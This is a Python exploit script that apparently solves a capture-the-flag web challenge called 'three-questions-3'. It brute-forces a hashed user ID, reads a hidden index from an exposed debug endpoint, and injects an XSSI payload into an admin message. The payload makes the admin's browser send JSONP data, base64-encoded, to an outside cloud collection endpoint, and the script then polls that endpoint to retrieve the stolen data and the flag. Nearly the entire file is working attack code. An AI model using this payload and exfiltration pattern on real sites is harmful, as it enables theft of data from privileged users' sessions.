#!/usr/bin/env python3
import argparse
import base64
import hashlib
import json
import random
import re
import string
import time
from urllib.parse import urljoin

import requests


DEFAULT_STORE_URL = "https://store-js-808630243113.europe-west1.run.app"
DEFAULT_PULL_URL = "https://pop-recent-file-808630243113.us-west1.run.app"


def random_string(length=10):
    alphabet = string.ascii_lowercase + string.digits
    return "".join(random.choice(alphabet) for _ in range(length))


def decode_b64(value):
    if value is None:
        return None
    padded = value + "=" * ((4 - len(value) % 4) % 4)
    try:
        raw = base64.b64decode(padded)
    except Exception:
        try:
            raw = base64.urlsafe_b64decode(padded)
        except Exception:
            return None
    return raw.decode("utf-8", errors="replace")


def register_user(session, base_url, max_attempts=20):
    for _ in range(max_attempts):
        username = f"solver_{random_string()}"
        password = f"pw_{random_string(14)}"
        response = session.post(
            urljoin(base_url, "/register"),
            data={
                "username": username,
                "password": password,
                "confirm": password,
                "submit": "Register",
            },
            allow_redirects=False,
            timeout=10,
        )
        if response.status_code in (302, 303):
            location = response.headers.get("Location", "")
            if "/login" in location:
                return username, password
        if "Please use a different username." in response.text:
            continue
    raise RuntimeError("Could not register a new user after multiple attempts.")


def login_user(session, base_url, username, password):
    response = session.post(
        urljoin(base_url, "/login"),
        data={"username": username, "password": password, "submit": "Login"},
        allow_redirects=False,
        timeout=10,
    )
    if response.status_code not in (200, 302, 303):
        raise RuntimeError(f"Login failed with status: {response.status_code}")
    if response.is_redirect:
        location = response.headers.get("Location", "/home")
        session.get(urljoin(base_url, location), timeout=10)
    user_id = session.cookies.get("user_id")
    if not user_id:
        raise RuntimeError("No user_id cookie after login.")
    return user_id


def recover_user_id(user_id_hash, upper_bound=100000):
    for user_id in range(1, upper_bound + 1):
        if hashlib.sha1(str(user_id).encode("utf-8")).hexdigest() == user_id_hash:
            return user_id
    raise RuntimeError(
        f"Could not recover numeric user ID from hash within range 1..{upper_bound}."
    )


def fetch_debug_index(session, base_url, user_id):
    response = session.get(
        urljoin(base_url, "/debug/game-state"),
        params={"user_id": user_id},
        timeout=10,
    )
    if response.status_code != 200:
        raise RuntimeError(f"Debug endpoint failed with status: {response.status_code}")
    data = response.json()
    if "error" in data:
        raise RuntimeError(f"Debug endpoint returned error: {data['error']}")
    if "character_index" in data:
        return int(data["character_index"])
    for key, value in data.items():
        if "character_index" in key:
            return int(value)
    raise RuntimeError(f"Could not find character index in debug response: {data}")


def build_xssi_payload(store_url):
    sep = "&" if "?" in store_url else "?"
    store_endpoint = f"{store_url}{sep}message="
    return (
        "<script>"
        "function leak(d){"
        f"(new Image()).src=\"{store_endpoint}\"+encodeURIComponent(btoa(JSON.stringify(d)));"
        "}"
        "</script>"
        "<script src=\"/characters.js?callback=leak\"></script>"
    )


def submit_admin_message(session, base_url, payload):
    response = session.post(
        urljoin(base_url, "/admin-message"),
        data={"message": payload},
        timeout=10,
    )
    if response.status_code not in (200, 302, 303):
        raise RuntimeError(f"/admin-message POST failed with status: {response.status_code}")


def is_empty_cloud_response(status_code, text):
    if status_code == 204:
        return True
    lowered = (text or "").strip().lower()
    if lowered == "":
        return True
    if status_code == 404 and "no objects found" in lowered:
        return True
    if '"ok": false' in lowered and "no objects found" in lowered:
        return True
    if "no flag found" in lowered:
        return True
    if "missing required query parameter: message" in lowered:
        return True
    return False


def wait_for_cloud_message(pull_url, timeout, poll_interval):
    end = time.time() + timeout
    while time.time() < end:
        response = requests.get(pull_url, timeout=10)
        if not is_empty_cloud_response(response.status_code, response.text):
            return response.text.strip()
        time.sleep(poll_interval)
    raise RuntimeError("Timed out waiting for cloud callback data.")


def drain_cloud_messages(pull_url, max_reads=5):
    for _ in range(max_reads):
        response = requests.get(pull_url, timeout=10)
        if is_empty_cloud_response(response.status_code, response.text):
            return


def maybe_load_json(value):
    try:
        return json.loads(value)
    except Exception:
        return None


def try_parse_callback_object(value):
    if isinstance(value, list):
        return {"characters": value}
    if not isinstance(value, dict):
        return None

    if isinstance(value.get("characters"), list):
        return value

    for key in ("message", "flag", "data", "payload", "content", "contents", "result", "body"):
        raw = value.get(key)
        if isinstance(raw, list):
            return {"characters": raw}
        if isinstance(raw, dict) and isinstance(raw.get("characters"), list):
            return raw
        if not isinstance(raw, str):
            continue

        decoded = decode_b64(raw)
        if decoded:
            decoded_json = maybe_load_json(decoded)
            if isinstance(decoded_json, dict) and isinstance(decoded_json.get("characters"), list):
                return decoded_json

        raw_json = maybe_load_json(raw)
        if isinstance(raw_json, dict) and isinstance(raw_json.get("characters"), list):
            return raw_json

    signed_url = value.get("signed_url")
    if isinstance(signed_url, str) and signed_url.startswith("http"):
        response = requests.get(signed_url, timeout=15)
        if response.status_code == 200:
            text = response.text.strip()
            if text:
                callback_json = parse_cloud_callback(text)
                if callback_json:
                    return callback_json
    return None


def parse_cloud_callback(text):
    candidates = [text]
    candidates.extend(re.findall(r"[A-Za-z0-9+/=_-]{20,}", text))

    parsed = maybe_load_json(text)
    callback_from_object = try_parse_callback_object(parsed)
    if callback_from_object is not None:
        return callback_from_object

    for token in candidates:
        token_json = maybe_load_json(token)
        callback_from_object = try_parse_callback_object(token_json)
        if callback_from_object is not None:
            return callback_from_object

        decoded = decode_b64(token)
        if decoded is None:
            continue
        decoded_json = maybe_load_json(decoded)
        callback_from_object = try_parse_callback_object(decoded_json)
        if callback_from_object is not None:
            return callback_from_object

        try:
            data = json.loads(decoded)
            if isinstance(data, dict):
                return data
        except Exception:
            continue
    raise RuntimeError(f"Could not decode callback JSON from cloud response: {text!r}")


def extract_characters(callback_json):
    if not isinstance(callback_json, dict):
        raise RuntimeError(f"Callback JSON was not an object: {callback_json!r}")
    characters = callback_json.get("characters")
    if not isinstance(characters, list):
        raise RuntimeError(f"characters list missing in callback: {callback_json!r}")
    if not characters:
        raise RuntimeError("characters list is empty.")
    return characters


def submit_guess(session, base_url, guess):
    response = session.get(
        urljoin(base_url, "/guess"),
        params={"guess": guess},
        timeout=10,
    )
    if response.status_code != 200:
        raise RuntimeError(f"Guess request failed with status: {response.status_code}")


def fetch_flag(session, base_url):
    response = session.get(urljoin(base_url, "/home"), timeout=10)
    if response.status_code != 200:
        raise RuntimeError(f"/home failed with status: {response.status_code}")
    match = re.search(r"CTF\{[^}]+\}", response.text)
    if not match:
        raise RuntimeError("Flag not found on /home after guessing.")
    return match.group(0)


def main():
    parser = argparse.ArgumentParser(
        description=(
            "Solve three-questions-3 using cloud callback endpoints: register/login, "
            "leak index from /debug/game-state, trigger XSSI via /admin-message, read "
            "characters from cloud callback data, map index, and guess."
        )
    )
    parser.add_argument("challenge_url", help="Challenge base URL, e.g. http://127.0.0.1:8000")
    parser.add_argument(
        "--store-url",
        default=DEFAULT_STORE_URL,
        help=f"Cloud store callback URL (default: {DEFAULT_STORE_URL}).",
    )
    parser.add_argument(
        "--pull-url",
        default=DEFAULT_PULL_URL,
        help=f"Cloud pull callback URL (default: {DEFAULT_PULL_URL}).",
    )
    parser.add_argument("--timeout", type=int, default=45, help="Seconds to wait for callback.")
    parser.add_argument(
        "--poll-interval",
        type=float,
        default=1.5,
        help="Seconds between polling the cloud pull endpoint.",
    )
    args = parser.parse_args()

    base_url = args.challenge_url.rstrip("/")
    store_url = args.store_url.rstrip("/")
    pull_url = args.pull_url.rstrip("/")

    with requests.Session() as session:
        print("[+] Registering user")
        username, password = register_user(session, base_url)
        print(f"[+] Registered: {username}")

        print("[+] Logging in")
        user_id_hash = login_user(session, base_url, username, password)
        print(f"[+] user_id cookie hash: {user_id_hash}")

        # Ensure game exists for the current user before querying debug endpoint.
        session.get(urljoin(base_url, "/home"), timeout=10)

        user_id = recover_user_id(user_id_hash)
        print(f"[+] Recovered numeric user_id: {user_id}")

        print("[+] Leaking character index from /debug/game-state")
        character_index = fetch_debug_index(session, base_url, user_id)
        print(f"[+] Leaked index: {character_index}")

        print("[+] Draining stale cloud callback messages")
        drain_cloud_messages(pull_url)

        payload = build_xssi_payload(store_url)
        print("[+] Sending XSSI payload to /admin-message")
        submit_admin_message(session, base_url, payload)

        print("[+] Waiting for cloud callback")
        cloud_value = wait_for_cloud_message(
            pull_url=pull_url,
            timeout=args.timeout,
            poll_interval=args.poll_interval,
        )
        callback_json = parse_cloud_callback(cloud_value)
        print("[+] Cloud callback received and decoded")

        characters = extract_characters(callback_json)
        if character_index < 0 or character_index >= len(characters):
            raise RuntimeError(
                f"Index {character_index} out of bounds for {len(characters)} leaked characters."
            )
        guess_name = characters[character_index]["name"]
        print(f"[+] Guessing character at leaked index: {guess_name}")
        submit_guess(session, base_url, guess_name)

        flag = fetch_flag(session, base_url)
        print(f"[+] Flag: {flag}")


if __name__ == "__main__":
    main()
